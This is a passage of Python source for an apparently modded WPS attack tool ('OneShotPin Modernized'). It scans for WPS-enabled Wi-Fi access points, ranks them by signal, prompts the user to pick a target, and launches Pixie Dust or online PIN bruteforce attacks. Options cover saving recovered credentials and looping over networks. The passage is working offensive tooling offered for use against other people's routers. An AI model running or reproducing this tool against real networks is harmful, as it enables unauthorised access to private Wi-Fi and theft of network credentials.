        self.vuln_list = vuln_list or []
        reports_fname = os.path.join(os.path.dirname(os.path.realpath(__file__)), 'reports', 'stored.csv')
        self.stored = []
        try:
            with open(reports_fname, 'r', newline='', encoding='utf-8', errors='replace') as file:
                csvReader = csv.reader(file, delimiter=';', quoting=csv.QUOTE_ALL)
                next(csvReader, None)
                for row in csvReader:
                    if len(row) >= 3:
                        self.stored.append((row[1], row[2]))
        except FileNotFoundError:
            pass

    def iw_scanner(self) -> Union[dict, bool]:
        cmd = f'iw dev {self.interface} scan'
        proc = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        networks = []
        current_net = {}

        for line in proc.stdout.splitlines():
            if line.startswith('command failed:'):
                print('[!] Error:', line)
                return False
            stripped = line.strip('\t')
            if stripped.startswith('BSS '):
                if current_net:
                    networks.append(current_net)
                match_bssid = re.search(r'BSS (\S+)', stripped)
                current_net = {
                    'BSSID': match_bssid.group(1).upper() if match_bssid else '',
                    'ESSID': '',
                    'Level': 0,
                    'Security type': 'Open',
                    'WPS': False,
                    'WPS locked': False,
                    'Model': '',
                    'Model number': '',
                    'Device name': ''
                }
            elif current_net:
                if stripped.startswith('SSID:'):
                    current_net['ESSID'] = codecs.decode(stripped.split(':', 1)[1].strip(), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
                elif 'signal:' in stripped:
                    match_sig = re.search(r'signal: ([+-]?\d+\.\d+) dBm', stripped)
                    if match_sig:
                        current_net['Level'] = int(float(match_sig.group(1)))
                elif stripped.startswith('capability:'):
                    if 'Privacy' in stripped:
                        current_net['Security type'] = 'WEP'
                elif stripped.startswith('RSN:'):
                    current_net['Security type'] = 'WPA2'
                elif stripped.startswith('WPA:'):
                    current_net['Security type'] = 'WPA'
                elif stripped.startswith('WPS:'):
                    current_net['WPS'] = True
                elif 'AP setup locked:' in stripped:
                    if '0x1' in stripped:
                        current_net['WPS locked'] = True
                elif stripped.startswith('* Model:'):
                    current_net['Model'] = stripped.split(':', 1)[1].strip()
                elif stripped.startswith('* Model Number:'):
                    current_net['Model number'] = stripped.split(':', 1)[1].strip()
                elif stripped.startswith('* Device name:'):
                    current_net['Device name'] = stripped.split(':', 1)[1].strip()
        if current_net:
            networks.append(current_net)

        networks = [n for n in networks if n['WPS']]
        if not networks:
            return False

        networks.sort(key=lambda x: x['Level'], reverse=True)
        return {i + 1: net for i, net in enumerate(networks)}

    def prompt_network(self) -> Optional[str]:
        networks = self.iw_scanner()
        if not networks:
            print('[-] No WPS networks found.')
            return None
        print(f"{'#':<4} {'BSSID':<18} {'ESSID':<25} {'Sec.':<8} {'PWR':<4} {'WSC device name':<27} {'WSC model'}")
        for n, net in networks.items():
            print(f"{n})  {net['BSSID']:<18} {net['ESSID'][:25]:<25} {net['Security type']:<8} {net['Level']:<4} {net['Device name'][:27]:<27} {net['Model']}")
        while True:
            networkNo = input('Select target (press Enter to refresh): ')
            if networkNo.lower() in ('r', '0', ''):
                return self.prompt_network()
            try:
                sel = int(networkNo)
                if sel in networks:
                    return networks[sel]['BSSID']
            except ValueError:
                pass
            print('Invalid number')


def ifaceUp(iface: str, down: bool = False) -> bool:
    action = 'down' if down else 'up'
    res = subprocess.run(f'ip link set {iface} {action}', shell=True, stdout=sys.stdout, stderr=sys.stdout)
    return res.returncode == 0


def die(msg: str) -> None:
    sys.stderr.write(msg + '\n')
    sys.exit(1)


if __name__ == '__main__':
    import argparse

    parser = argparse.ArgumentParser(
        description='OneShotPin Modernized - modded by BiRi_B@B@ & Onyx',
        epilog='Example: python3 birihack_modern.py -i wlan0 -K'
    )
    parser.add_argument('-i', '--interface', type=str, required=True, help='Wireless interface name')
    parser.add_argument('-b', '--bssid', type=str, help='Target AP BSSID')
    parser.add_argument('-p', '--pin', type=str, help='Target WPS PIN')
    parser.add_argument('-K', '--pixie-dust', action='store_true', help='Run Pixie Dust attack')
    parser.add_argument('-F', '--pixie-force', action='store_true', help='Pixiewps full range force')
    parser.add_argument('-X', '--show-pixie-cmd', action='store_true', help='Print Pixiewps command')
    parser.add_argument('-B', '--bruteforce', action='store_true', help='Run online bruteforce')
    parser.add_argument('-d', '--delay', type=float, help='Delay between pin attempts')
    parser.add_argument('-w', '--write', action='store_true', help='Save credentials on success')
    parser.add_argument('--iface-down', action='store_true', help='Bring interface down on finish')
    parser.add_argument('--vuln-list', type=str, default=os.path.join(os.path.dirname(os.path.realpath(__file__)), 'vulnwsc.txt'), help='Vulnerable devices list')
    parser.add_argument('-l', '--loop', action='store_true', help='Run in infinite loop')
    parser.add_argument('-r', '--reverse-scan', action='store_true', help='Reverse scan order')
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose logging')

    args = parser.parse_args()

    if sys.version_info < (3, 8):
        die("Requires Python 3.8 or higher.")
    if os.getuid() != 0:
        die("Run script as root.")

    if not ifaceUp(args.interface):
        die(f'Unable to bring interface "{args.interface}" up.')

    while True:
        try:
            if not args.bssid:
                vuln_list = []
                try:
                    with open(args.vuln_list, 'r', encoding='utf-8') as f:
                        vuln_list = f.read().splitlines()
                except FileNotFoundError:
                    pass
                scanner = WiFiScanner(args.interface, vuln_list)
                if not args.loop:
                    print('[*] Scanning for available WPS networks...')
                args.bssid = scanner.prompt_network()

            if args.bssid:
                companion = Companion(args.interface, args.write, print_debug=args.verbose)
                if args.bruteforce:
                    companion.smart_bruteforce(args.bssid, args.pin, args.delay)
                else:
                    companion.single_connection(args.bssid, args.pin, args.pixie_dust,
                                                args.show_pixie_cmd, args.pixie_force)
            if not args.loop:
                break
            args.bssid = None
        except KeyboardInterrupt:
            if args.loop:
                if input("\n[?] Exit script? [N/y] ").lower() == 'y':
                    print("Aborting…\nStay With\nTHBD")
                    break
                args.bssid = None
            else:
                print("\nAborting…\nStay With\nTHBD")
                break

    if args.iface_down:
        ifaceUp(args.interface, down=True)